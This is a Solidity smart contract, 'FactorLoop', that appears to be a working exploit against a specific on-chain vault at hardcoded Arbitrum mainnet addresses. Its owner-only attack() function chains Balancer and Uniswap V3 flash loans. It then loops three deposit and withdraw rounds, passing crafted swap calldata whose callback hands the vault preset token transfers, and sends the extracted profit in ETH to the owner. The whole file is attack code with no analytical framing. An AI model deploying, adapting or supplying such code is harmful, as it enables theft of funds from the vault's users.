// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IOpenOceanCaller {
    struct CallDescription { uint256 target; uint256 gasLimit; uint256 value; bytes data; }
    function makeCalls(CallDescription[] memory desc) external;
}
interface IOpenOceanExchange {
    struct SwapDescription {
        IERC20 srcToken; IERC20 dstToken; address srcReceiver; address dstReceiver;
        uint256 amount; uint256 minReturnAmount; uint256 guaranteedAmount;
        uint256 flags; address referrer; bytes permit;
    }
}
interface IVaultGenesis is IERC20 {
    function deposit(uint256 amount, address receiver, uint256 minShares, bytes[] calldata data) external returns (uint256);
    function withdraw(uint256 shares, address receiver, address owner, uint256 minAmount, bytes[] calldata data) external returns (uint256);
    function calculateSwapAmountsForWithdraw(uint256 shares) external view returns (uint256[] memory);
    function totalSupply() external view returns (uint256);
    function underlyingAssetsBalance() external view returns (uint256[] memory);
}
interface IFlashLoanRecipient {
    function receiveFlashLoan(IERC20[] memory tokens, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory userData) external;
}
interface IBalancerVault {
    function flashLoan(IFlashLoanRecipient recipient, IERC20[] memory tokens, uint256[] memory amounts, bytes memory userData) external;
}
interface IUniswapV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}
interface IUniV3Router {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 deadline; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
interface IWETH is IERC20 { function withdraw(uint256) external; }
interface ICamelotV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface ICamelotV2Pair4 is ICamelotV2Pair {
    function getReserves() external view returns (uint112, uint112, uint16, uint16);
}
interface ISushiV2Pair is ICamelotV2Pair {
    function getReserves() external view returns (uint112, uint112, uint32);
}

contract FactorLoop is IFlashLoanRecipient, IOpenOceanCaller {
    event Profit(address indexed to, uint256 amount);
    address public immutable owner;

    constructor() {
        owner = msg.sender;
    }
    address constant VAULT = 0xe5cD0D83AFDdF3e3696861dF9DeBBb417C7378b4;
    address constant ROUTER = 0x6352a56caadC4F1E25CD6c75970Fa768A3304e64;
    address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address constant UNI_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
    address constant GNS_POOL = 0xC91B7b39BBB2c733f0e7459348FD0c80259c8471;
    address constant VELA_POOL = 0x0cE541eAC2aDf14C8EEeB36D588A5DB21Df9e6C6;
    address constant VELA_PAIR = 0x4c0A68dd92449Fc06c1A651E9eb1dFfB61D64e18;
    address constant DPX_PAIR = 0x0C1Cf6883efA1B496B01f654E247B9b419873054;

    address constant USDCe = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant GMX = 0xfc5A1A6EB076a2C7aD06eD22C90d7E710E35ad0a;
    address constant DPX = 0x6C2C06790b3E3E3c38e12Ee22F8183b37a13EE55;
    address constant VELA = 0x088cd8f5eF3652623c22D48b1605DCfE860Cd704;
    address constant GNS = 0x18c11FD286C5EC11c3b683Caa813B77f5163A122;

    uint256 constant D = 10_000e6;
    uint256 constant L_GMX = 36_087_600_000_000_000_000;
    uint256 constant L_DPX = 260_000_000_000_000_000_000_000;
    uint256 constant L_USDC = 10_001_000_000;
    uint256 constant L_WETH = 0.005 ether;
    uint256 constant L_GNS = 240_928_000_000_000_000_000;
    uint256 constant L_VELA = 20_704_000_000_000_000_000_000;

    uint256 constant GNS_BUFFER_WETH = 0.0003 ether;
    uint256 constant VELA_BUFFER = 500 ether;
    uint256 constant DPX_BUFFER = 28_000 ether;

    address[4] internal assets = [GMX, DPX, VELA, GNS];
    uint256[4] internal cap0 = [uint256(36_087_600_000_000_000_000), 260_000_000_000_000_000_000_000, 20_704_000_000_000_000_000_000, 240_928_000_000_000_000_000];
    uint256[4] internal cap1 = [uint256(3_526_000_000_000_000_000), 240_000_000_000_000_000_000_000, 7_968_000_000_000_000_000_000, 58_150_000_000_000_000_000];
    uint256[4] internal cap2 = [uint256(654_000_000_000_000_000), 220_000_000_000_000_000_000_000, 2_875_000_000_000_000_000_000, 16_703_000_000_000_000_000];

    bytes4 constant SWAP_SEL = bytes4(keccak256("swap(address,(address,address,address,address,uint256,uint256,uint256,uint256,address,bytes),(uint256,uint256,uint256,bytes)[])"));

    receive() external payable {}

    function attack() external {
        require(msg.sender == owner, "owner");
        IERC20[] memory tokens = new IERC20[](4);
        tokens[0] = IERC20(DPX);
        tokens[1] = IERC20(WETH);
        tokens[2] = IERC20(GMX);
        tokens[3] = IERC20(USDCe);
        uint256[] memory amounts = new uint256[](4);
        amounts[0] = L_DPX;
        amounts[1] = L_WETH;
        amounts[2] = L_GMX;
        amounts[3] = L_USDC;
        IBalancerVault(BALANCER).flashLoan(this, tokens, amounts, "");
        uint256 profit = IERC20(WETH).balanceOf(address(this));
        if (profit > 0) {
            IWETH(WETH).withdraw(profit);
            emit Profit(msg.sender, profit);
            (bool ok,) = msg.sender.call{value: profit}("");
            require(ok, "eth transfer");
        }
    }

    function receiveFlashLoan(IERC20[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) external override {
        require(msg.sender == BALANCER, "balancer");
        IERC20(USDCe).approve(VAULT, type(uint256).max);
        IERC20(WETH).approve(UNI_ROUTER, type(uint256).max);
        IERC20(GMX).approve(UNI_ROUTER, type(uint256).max);
        IERC20(GNS).approve(UNI_ROUTER, type(uint256).max);

        IUniV3Router(UNI_ROUTER).exactInputSingle(IUniV3Router.ExactInputSingleParams({
            tokenIn: WETH, tokenOut: GNS, fee: 3000, recipient: address(this),
            deadline: block.timestamp, amountIn: GNS_BUFFER_WETH, amountOutMinimum: 0, sqrtPriceLimitX96: 0
        }));
        _buyPair(VELA_PAIR, VELA_BUFFER, true);
        _buyPair(DPX_PAIR, DPX_BUFFER, true);

        IUniswapV3Pool(GNS_POOL).flash(address(this), L_GNS, 0, "");

        IERC20(GMX).transfer(BALANCER, amounts[2]);
        IERC20(DPX).transfer(BALANCER, amounts[0]);
        IERC20(USDCe).transfer(BALANCER, amounts[3]);

        uint256 gmxLeft = IERC20(GMX).balanceOf(address(this));
        if (gmxLeft > 0) {
            IUniV3Router(UNI_ROUTER).exactInputSingle(IUniV3Router.ExactInputSingleParams({
                tokenIn: GMX, tokenOut: WETH, fee: 3000, recipient: address(this),
                deadline: block.timestamp, amountIn: gmxLeft, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            }));
        }
        uint256 gnsLeft = IERC20(GNS).balanceOf(address(this));
        if (gnsLeft > 0) {
            IUniV3Router(UNI_ROUTER).exactInputSingle(IUniV3Router.ExactInputSingleParams({
                tokenIn: GNS, tokenOut: WETH, fee: 3000, recipient: address(this),
                deadline: block.timestamp, amountIn: gnsLeft, amountOutMinimum: 0, sqrtPriceLimitX96: 0
            }));
        }
        _sellPair(VELA_PAIR, IERC20(VELA).balanceOf(address(this)), true);
        _sellPair(DPX_PAIR, IERC20(DPX).balanceOf(address(this)), true);
        IERC20(WETH).transfer(BALANCER, amounts[1]);
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        if (msg.sender == GNS_POOL) {
            IUniswapV3Pool(VELA_POOL).flash(address(this), L_VELA, 0, "");
            IERC20(GNS).transfer(GNS_POOL, L_GNS + fee0);
        } else if (msg.sender == VELA_POOL) {
            _runThreeRounds();
            IERC20(VELA).transfer(VELA_POOL, L_VELA + fee0);
        } else {
            revert("pool");
        }
    }

    function _runThreeRounds() internal {
        for (uint256 r = 0; r < 3; r++) {
            bytes[] memory d = new bytes[](4);
            for (uint256 i = 0; i < 4; i++) {
                d[i] = _depositLeg(assets[i], D * 2500 / 10000, _cap(r, i));
            }
            uint256 shares = IVaultGenesis(VAULT).deposit(D, address(this), 0, d);
            uint256[] memory wa = IVaultGenesis(VAULT).calculateSwapAmountsForWithdraw(shares);
            bytes[] memory wd = new bytes[](4);
            for (uint256 i = 0; i < 4; i++) wd[i] = _withdrawLeg(assets[i], wa[i]);
            IVaultGenesis(VAULT).withdraw(shares, address(this), address(this), 0, wd);
        }
    }

    function _cap(uint256 r, uint256 i) internal view returns (uint256) {
        if (r == 0) return cap0[i];
        if (r == 1) return cap1[i];
        return cap2[i];
    }

    function _depositLeg(address asset, uint256 swapAmt, uint256 cap) internal view returns (bytes memory) {
        CallDescription[] memory calls = new CallDescription[](1);
        calls[0] = CallDescription({
            target: uint256(uint160(asset)), gasLimit: 0, value: 0,
            data: abi.encodeWithSelector(IERC20.transfer.selector, VAULT, cap)
        });
        IOpenOceanExchange.SwapDescription memory desc = IOpenOceanExchange.SwapDescription({
            srcToken: IERC20(USDCe), dstToken: IERC20(asset), srcReceiver: address(this), dstReceiver: VAULT,
            amount: swapAmt, minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
        });
        return abi.encodeWithSelector(SWAP_SEL, address(this), desc, calls);
    }

    function _withdrawLeg(address asset, uint256 amount) internal view returns (bytes memory) {
        CallDescription[] memory calls = new CallDescription[](1);
        calls[0] = CallDescription({
            target: uint256(uint160(USDCe)), gasLimit: 0, value: 0,
            data: abi.encodeWithSelector(IERC20.transfer.selector, VAULT, uint256(1))
        });
        IOpenOceanExchange.SwapDescription memory desc = IOpenOceanExchange.SwapDescription({
            srcToken: IERC20(asset), dstToken: IERC20(USDCe), srcReceiver: address(this), dstReceiver: VAULT,
            amount: amount, minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
        });
        return abi.encodeWithSelector(SWAP_SEL, address(this), desc, calls);
    }

    function makeCalls(CallDescription[] memory calls) external override {
        require(msg.sender == ROUTER, "router");
        for (uint256 i = 0; i < calls.length; i++) {
            (bool ok, bytes memory ret) = address(uint160(calls[i].target)).call{value: calls[i].value}(calls[i].data);
            if (!ok) assembly { revert(add(ret, 32), mload(ret)) }
        }
    }

    function _pairData(address pair) internal view returns (uint256 r0, uint256 r1, uint256 feeDenom, uint256 fee0, uint256 fee1) {
        if (pair == VELA_PAIR) {
            (uint112 a, uint112 b, uint16 f0, uint16 f1) = ICamelotV2Pair4(pair).getReserves();
            return (a, b, 100000, f0, f1);
        }
        (uint112 a, uint112 b,) = ISushiV2Pair(pair).getReserves();
        return (a, b, 1000, 3, 3);
    }

    function _buyPair(address pair, uint256 wantToken, bool token0IsToken) internal {
        (uint256 r0, uint256 r1, uint256 denom, uint256 fee0, uint256 fee1) = _pairData(pair);
        uint256 rin = token0IsToken ? r1 : r0;
        uint256 rout = token0IsToken ? r0 : r1;
        uint256 feeIn = token0IsToken ? fee1 : fee0;
        uint256 amountIn = wantToken * rin * denom / ((rout - wantToken) * (denom - feeIn)) + 1;
        IERC20(WETH).transfer(pair, amountIn);
        if (token0IsToken) ICamelotV2Pair(pair).swap(wantToken, 0, address(this), "");
        else ICamelotV2Pair(pair).swap(0, wantToken, address(this), "");
    }

    function _sellPair(address pair, uint256 amountToken, bool token0IsToken) internal {
        if (amountToken == 0) return;
        (uint256 r0, uint256 r1, uint256 denom, uint256 fee0, uint256 fee1) = _pairData(pair);
        uint256 rin = token0IsToken ? r0 : r1;
        uint256 rout = token0IsToken ? r1 : r0;
        uint256 feeIn = token0IsToken ? fee0 : fee1;
        uint256 amountInAfterFee = amountToken * (denom - feeIn);
        uint256 amountOut = amountInAfterFee * rout / (rin * denom + amountInAfterFee);
        address token = token0IsToken ? ICamelotV2Pair(pair).token0() : ICamelotV2Pair(pair).token1();
        IERC20(token).transfer(pair, amountToken);
        if (token0IsToken) ICamelotV2Pair(pair).swap(0, amountOut, address(this), "");
        else ICamelotV2Pair(pair).swap(amountOut, 0, address(this), "");
    }
}
